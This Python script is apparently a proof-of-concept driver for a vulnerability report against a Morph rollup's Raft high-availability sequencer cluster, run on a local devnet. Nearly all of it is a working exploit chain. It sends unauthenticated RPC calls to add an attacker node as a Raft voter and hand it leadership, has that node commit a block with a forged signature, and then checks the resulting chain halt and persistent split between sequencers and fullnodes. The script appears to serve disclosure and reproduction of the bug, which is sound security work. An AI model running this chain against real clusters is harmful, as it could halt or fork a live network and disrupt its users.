#!/usr/bin/env python3
"""H-M-21 Raft HA PoC driver — runs on the GitHub Actions host against the
local devnet cluster (all localhost ports, no live probing, no funds).

Chain under test (each step is a separate, unprivileged process talking only
to published localhost RPC ports — no token, no sequencer key):
  1. JOIN:    ha_addServerAsVoter(attacker-node) via unauthenticated HA RPC.
  2. CATCHUP: attacker node + EL join and replay the Raft log to cluster head.
  3. TRANSFER: ha_transferLeaderToServer(attacker-node) via unauthenticated
              HA RPC; attacker becomes Raft leader.
  4. FAKE:    attacker leader (patched build, MORPH_POC_FAKE_SIGN=1, NO
              sequencer key) commits ONE block with a random 65-byte
              signature via Raft. The patch lives ONLY on the attacker node;
              the 3 HA members run pristine morph @ b65aae41.
  5. APPLY:   all 3 HA members' geth contain the fake block at height H.
  6. REJECT:  fullnodes node-0/node-1 receive the fake block via P2P,
              VerifyBlockSignature fails ("Block signature invalid, banning
              peer"), their EL heads stay at H-1.
  7. HALT:    for 5 min nothing advances: HA heads frozen at H, fullnode
              heads frozen at H-1 (attacker leader produces nothing more).
  8. SPLIT:   leadership handed back to honest ha-node-0; it produces H+1
              (valid sig, parent = fake H); HA advances to H+1 but fullnodes
              STILL cannot apply it (parent missing) — split persists.

Gates: G0 = this script runs end to end; G1 = a second workflow run gives
the same verdict; G2 = steps 5+6+7+8 measured from logs/state (never from
"RPC returned success" alone); G3 = steps 1+3 executed here, by this
separate process, with no Authorization header and no key material.

Writes poc/RESULT.json and prints a VERDICT block. Exit 0 only if every
gate passes; exit 1 otherwise (logs/artifacts are still uploaded).
"""
import json
import os
import subprocess
import sys
import time
import urllib.request

# ---- endpoints (published localhost ports from the compose files) ----
HA = ["http://127.0.0.1:9501", "http://127.0.0.1:9601", "http://127.0.0.1:9701"]
HA0 = HA[0]
ATK_RPC = "http://127.0.0.1:9801"
HA_EL = ["http://127.0.0.1:9145", "http://127.0.0.1:9245", "http://127.0.0.1:9345"]
ATK_EL = "http://127.0.0.1:9445"
EL0 = "http://127.0.0.1:8545"   # node-0 fullnode EL
EL1 = "http://127.0.0.1:8645"   # node-1 fullnode EL

ATK_ID = "attacker-node"
ATK_ADDR = "attacker-node:9400"
HONEST_ID = "ha-node-0"
HONEST_ADDR = "ha-node-0:9400"

RESULT = {"run_label": os.environ.get("POC_RUN_LABEL", "run1"),
          "morph_ref": "b65aae416f30423a6cbc12290d52aaf1acc0063d",
          "tm_ref": "v0.3.12 (c6602384)",
          "phases": {}, "gates": {}, "fake_block": {}, "heads": {}}


def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


def rpc(url, method, params=None, timeout=10):
    """Plain JSON-RPC POST. No Authorization header is ever sent (G3)."""
    body = json.dumps({"jsonrpc": "2.0", "id": 1,
                       "method": method, "params": params or []}).encode()
    req = urllib.request.Request(url, data=body,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        out = json.load(resp)
    if "error" in out:
        raise RuntimeError(f"{method} -> {out['error']}")
    return out.get("result")


def eth_block_number(url):
    return int(rpc(url, "eth_blockNumber"), 16)


def eth_block_by_number(url, n):
    return rpc(url, "eth_getBlockByNumber", [hex(n), False])


def ha_membership(url):
    return rpc(url, "ha_clusterMembership")


def ha_leader(url):
    return rpc(url, "ha_leaderWithID")


def docker_logs(container, tail=3000):
    r = subprocess.run(["docker", "logs", "--tail", str(tail), container],
                       capture_output=True, text=True, timeout=120)
    return r.stdout + r.stderr


def wait_until(desc, fn, timeout, poll=5):
    """fn() -> (ok, detail). Returns (ok, detail, elapsed)."""
    t0 = time.time()
    last = None
    while time.time() - t0 < timeout:
        try:
            ok, last = fn()
        except Exception as e:  # noqa: BLE001 - keep polling through blips
            last = f"error: {e}"
            ok = False
        if ok:
            return True, last, time.time() - t0
        time.sleep(poll)
    return False, last, time.time() - t0


def phase(name):
    log(f"=== PHASE {name} ===")
    RESULT["phases"][name] = {"status": "running"}


def done(name, ok, evidence):
    RESULT["phases"][name] = {"status": "PASS" if ok else "FAIL",
                              "evidence": evidence}
    log(f"--- PHASE {name}: {'PASS' if ok else 'FAIL'} — {evidence}")
    return ok


def main():
    overall = True

    # ---- PHASE 0: cluster healthy (precondition, not a gate) ----
    phase("0-cluster-healthy")
    def healthy():
        try:
            leader = ha_leader(HA0)
            h0 = eth_block_number(HA_EL[0])
            h1 = eth_block_number(HA_EL[1])
            h2 = eth_block_number(HA_EL[2])
            f0 = eth_block_number(EL0)
            # Heads may differ by a block between sequential polls (2s/block).
            ok = bool(leader and leader.get("id")) and h0 > 0 and \
                abs(h0 - h1) <= 1 and abs(h0 - h2) <= 1
            return ok, {"leader": leader, "ha_heads": [h0, h1, h2],
                        "fullnode_heads": [f0, eth_block_number(EL1)],
                        "no_auth_log_on_ha_node_0":
                            "write APIs are unprotected" in docker_logs(
                                "ha-node-0", tail=500)}
        except Exception as e:  # noqa: BLE001
            return False, f"error: {e}"
    ok, ev, _ = wait_until("cluster healthy", healthy, timeout=900, poll=10)
    overall &= done("0-cluster-healthy", ok, ev)
    if not ok:
        return finish(overall)
    RESULT["heads"]["pre_attack_ha"] = ev["ha_heads"]
    RESULT["heads"]["pre_attack_fullnode"] = ev["fullnode_heads"]

    # ---- PHASE 1: JOIN via unauthenticated RPC (G3-a) ----
    phase("1-join-noauth")
    try:
        # Suffrage is an int on the wire (hashicorp/raft enum): 0=Voter.
        m0 = ha_membership(HA0)
        ver = m0["version"]
        members0 = [(s["id"], s["suffrage"]) for s in m0["servers"]]
        try:
            rpc(HA0, "ha_addServerAsVoter", [ATK_ID, ATK_ADDR, ver])
        except RuntimeError:
            # Config version may have moved; retry once with a fresh read.
            ver = ha_membership(HA0)["version"]
            rpc(HA0, "ha_addServerAsVoter", [ATK_ID, ATK_ADDR, ver])
        m1 = ha_membership(HA0)
        members1 = [(s["id"], s["suffrage"]) for s in m1["servers"]]
        atk = [s for s in m1["servers"] if s["id"] == ATK_ID]
        ok = len(atk) == 1 and atk[0]["suffrage"] == 0  # 0 == Voter
        ev = {"before": members0, "after": members1,
              "note": "ha_addServerAsVoter sent with NO Authorization header; "
                      "suffrage 0 == Voter"}
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("1-join-noauth", ok, ev)
    if not ok:
        return finish(overall)

    # ---- PHASE 2: attacker node + EL catch up via Raft replay ----
    phase("2-attacker-catchup")
    def caught_up():
        try:
            info = rpc(ATK_RPC, "ha_nodeInfo")
            signers = info.get("signerAddrs", None)
            ah = eth_block_number(ATK_EL)
            hh = eth_block_number(HA_EL[0])
            ok = (signers == []) and ah >= hh - 2 and hh > 0
            return ok, {"attacker_signerAddrs": signers,
                        "attacker_el_head": ah, "ha_el0_head": hh}
        except Exception as e:  # noqa: BLE001
            return False, f"error: {e}"
    ok, ev, _ = wait_until("attacker catch-up", caught_up, timeout=900, poll=10)
    overall &= done("2-attacker-catchup", ok, ev)
    if not ok:
        return finish(overall)

    # ---- PHASE 3: TRANSFER leadership to attacker, no token (G3-b) ----
    phase("3-transfer-leader-noauth")
    try:
        rpc(HA0, "ha_transferLeaderToServer", [ATK_ID, ATK_ADDR])
        def is_attacker_leader():
            try:
                l = ha_leader(HA0)
                return (l or {}).get("id") == ATK_ID, l
            except Exception as e:  # noqa: BLE001
                return False, f"error: {e}"
        ok, ev, _ = wait_until("attacker leader", is_attacker_leader,
                               timeout=120, poll=5)
        ev = {"leader": ev, "note": "ha_transferLeaderToServer sent with NO "
              "Authorization header; attacker holds no sequencer key"}
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("3-transfer-leader-noauth", ok, ev)
    if not ok:
        return finish(overall)

    # ---- PHASE 4 PRE-CHECK (run4): patch must be live on the attacker ----
    # The fake-sign branch only runs inside roleCheckRoutine; in run3-g1 the
    # loop never started (gate: signer != nil), so no POC-FAKE-SIGN line ever
    # appeared and the driver waited the full 300 s for a block that could
    # never come. Fail fast when the patch is not live instead.
    phase("4-precheck-patch-live")
    def patch_live():
        try:
            lg = docker_logs("attacker-node", tail=5000)
            hits = [ln for ln in lg.splitlines()
                    if "POC-FAKE-SIGN: attacker leader active" in ln]
            return bool(hits), {"poc_fake_sign_lines": hits[:2]}
        except Exception as e:  # noqa: BLE001
            return False, f"error: {e}"
    ok, ev, _ = wait_until("patch live", patch_live, timeout=60, poll=5)
    if not ok:
        ev = {"error": "patch tidak aktif — no POC-FAKE-SIGN line in "
              "attacker-node log within 60 s of leadership transfer"}
    overall &= done("4-precheck-patch-live", ok, ev)
    if not ok:
        return finish(overall)

    # ---- PHASE 4: fake block committed by attacker leader ----
    phase("4-fake-block")
    h_pre = eth_block_number(HA_EL[0])
    def fake_appeared():
        try:
            ah = eth_block_number(ATK_EL)
            hh = eth_block_number(HA_EL[0])
            if ah > h_pre and hh >= ah:
                blk = eth_block_by_number(ATK_EL, ah)
                return True, {"height": ah, "hash": blk["hash"],
                              "ha_el0_head": hh}
            return False, {"attacker_el_head": ah, "ha_el0_head": hh,
                           "waiting_above": h_pre}
        except Exception as e:  # noqa: BLE001
            return False, f"error: {e}"
    ok, ev, _ = wait_until("fake block", fake_appeared, timeout=300, poll=5)
    if ok:
        h_fake = ev["height"]
        hash_fake = ev["hash"]
        RESULT["fake_block"] = {"height": h_fake, "hash": hash_fake}
        # Attacker log must show the POC-FAKE-SIGN lines for this height/hash.
        atk_log = docker_logs("attacker-node", tail=5000)
        sig_lines = [ln for ln in atk_log.splitlines()
                     if "POC-FAKE-SIGN" in ln and str(h_fake) in ln]
        hash_lines = [ln for ln in sig_lines if hash_fake[2:10] in ln]
        ev = {**ev, "poc_fake_sign_lines": sig_lines[:4],
              "hash_in_fake_sign_log": bool(hash_lines)}
        ok = bool(sig_lines) and bool(hash_lines)
    overall &= done("4-fake-block", ok, ev)
    if not ok:
        return finish(overall)

    # ---- PHASE 5: ALL HA members' geth applied the fake block (G2-a) ----
    phase("5-ha-applied")
    try:
        hashes = []
        for url in HA_EL:
            blk = eth_block_by_number(url, h_fake)
            hashes.append(blk["hash"] if blk else None)
        ok = all(h == hash_fake for h in hashes)
        ev = {"height": h_fake, "expected_hash": hash_fake,
              "ha_el_hashes": hashes}
        # Corroborate from morphnode logs (ApplyBlockV2 success at H_fake).
        log_hits = []
        for c in ("ha-node-0", "ha-node-1", "ha-node-2"):
            lg = docker_logs(c, tail=2000)
            hit = [ln for ln in lg.splitlines()
                   if "ApplyBlockV2 success" in ln and f"number={h_fake}" in ln]
            log_hits.append(bool(hit))
        ev["apply_success_in_node_logs"] = log_hits
        # The geth state (fake hash present at H on all 3 ELs) IS the
        # application proof; the node log lines are corroboration only and
        # do not gate the phase (log verbosity may vary).
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("5-ha-applied", ok, ev)
    RESULT["heads"]["fake_height_ha"] = [eth_block_number(u) for u in HA_EL]

    # ---- PHASE 6: fullnodes REJECT the fake block via P2P (G2-b) ----
    phase("6-fullnode-reject")
    try:
        f0_pre = eth_block_number(EL0)
        f1_pre = eth_block_number(EL1)
        time.sleep(120)  # give gossip + verify time; heads must NOT move
        f0_post = eth_block_number(EL0)
        f1_post = eth_block_number(EL1)
        heads_frozen = (f0_pre == f0_post == h_fake - 1 and
                        f1_pre == f1_post == h_fake - 1)
        reject = {}
        for c in ("node-0", "node-1"):
            lg = docker_logs(c, tail=4000)
            lines = [ln for ln in lg.splitlines()
                     if "Block signature invalid, banning peer" in ln
                     and hash_fake[2:10] in ln]
            lines_n = [ln for ln in lg.splitlines()
                       if "Block signature invalid, banning peer" in ln
                       and f"number={h_fake}" in ln]
            reject[c] = {"hash_match_lines": lines[:2],
                         "number_match_lines": lines_n[:2]}
        ok = heads_frozen and all(v["hash_match_lines"] or
                                  v["number_match_lines"]
                                  for v in reject.values())
        ev = {"fake_height": h_fake, "hash": hash_fake,
              "fullnode_heads_before": [f0_pre, f1_pre],
              "fullnode_heads_after_120s": [f0_post, f1_post],
              "heads_frozen_at_H_minus_1": heads_frozen,
              "reject_log": reject}
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("6-fullnode-reject", ok, ev)

    # ---- PHASE 7: HALT — 5 min, nothing advances (G2-c) ----
    phase("7-halt-5min")
    try:
        samples = []
        for _ in range(10):
            samples.append({"ha": [eth_block_number(u) for u in HA_EL],
                            "fn": [eth_block_number(EL0), eth_block_number(EL1)]})
            time.sleep(30)
        ha_frozen = all(s["ha"] == [h_fake] * 3 for s in samples)
        fn_frozen = all(s["fn"] == [h_fake - 1] * 2 for s in samples)
        ok = ha_frozen and fn_frozen
        ev = {"samples": samples, "ha_frozen_at_H": ha_frozen,
              "fullnode_frozen_at_H_minus_1": fn_frozen}
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("7-halt-5min", ok, ev)

    # ---- PHASE 8: hand leadership back; split PERSISTS (G2-d) ----
    phase("8-split-persists-after-handback")
    try:
        rpc(HA0, "ha_transferLeaderToServer", [HONEST_ID, HONEST_ADDR])
        def honest_advanced():
            try:
                hh = eth_block_number(HA_EL[0])
                if hh >= h_fake + 1:
                    blk = eth_block_by_number(HA_EL[0], h_fake + 1)
                    return True, {"ha_el0_head": hh,
                                  "H_plus_1_hash": blk["hash"],
                                  "H_plus_1_parent": blk["parentHash"],
                                  "fake_hash": hash_fake,
                                  "parent_is_fake": blk["parentHash"] == hash_fake}
                return False, {"ha_el0_head": hh}
            except Exception as e:  # noqa: BLE001
                return False, f"error: {e}"
        ok, ev, _ = wait_until("honest H+1", honest_advanced,
                               timeout=300, poll=5)
        if ok:
            time.sleep(120)
            f0 = eth_block_number(EL0)
            f1 = eth_block_number(EL1)
            ev = {**ev, "fullnode_heads_after_120s": [f0, f1],
                  "fullnode_still_at_H_minus_1": f0 == f1 == h_fake - 1}
            ok = ev["parent_is_fake"] and ev["fullnode_still_at_H_minus_1"]
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("8-split-persists-after-handback", ok, ev)
    RESULT["heads"]["final_ha"] = [eth_block_number(u) for u in HA_EL]
    RESULT["heads"]["final_fullnode"] = [eth_block_number(EL0),
                                         eth_block_number(EL1)]
    return finish(overall)


def finish(overall):
    ph = RESULT["phases"]
    g = {
        "G0-poc-compiles-and-runs":
            ph.get("0-cluster-healthy", {}).get("status") == "PASS",
        "G1-reproduced-clean-state":
            "SECOND RUN — compare with run1 RESULT.json (same verdict + same "
            "phase pattern); set manually after run2",
        "G2-real-impact-measured":
            all(ph.get(p, {}).get("status") == "PASS" for p in
                ("5-ha-applied", "6-fullnode-reject", "7-halt-5min",
                 "8-split-persists-after-handback")),
        "G3-unprivileged-trigger":
            all(ph.get(p, {}).get("status") == "PASS" for p in
                ("1-join-noauth", "2-attacker-catchup", "3-transfer-leader-noauth")),
    }
    RESULT["gates"] = g
    RESULT["verdict"] = ("H-M-21 CONFIRMED BY EXECUTION — all chain links "
                         "executed" if overall and g["G2-real-impact-measured"]
                         and g["G3-unprivileged-trigger"]
                         else "NOT CONFIRMED — see failing phases")
    out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "RESULT.json")
    with open(out, "w") as f:
        json.dump(RESULT, f, indent=2)
    print("=" * 70)
    print("VERDICT:", RESULT["verdict"])
    print("GATES:", json.dumps(g, indent=2))
    print("RESULT.json:", out)
    print("=" * 70)
    return 0 if (overall and g["G2-real-impact-measured"]
                 and g["G3-unprivileged-trigger"]) else 1


if __name__ == "__main__":
    sys.exit(main())
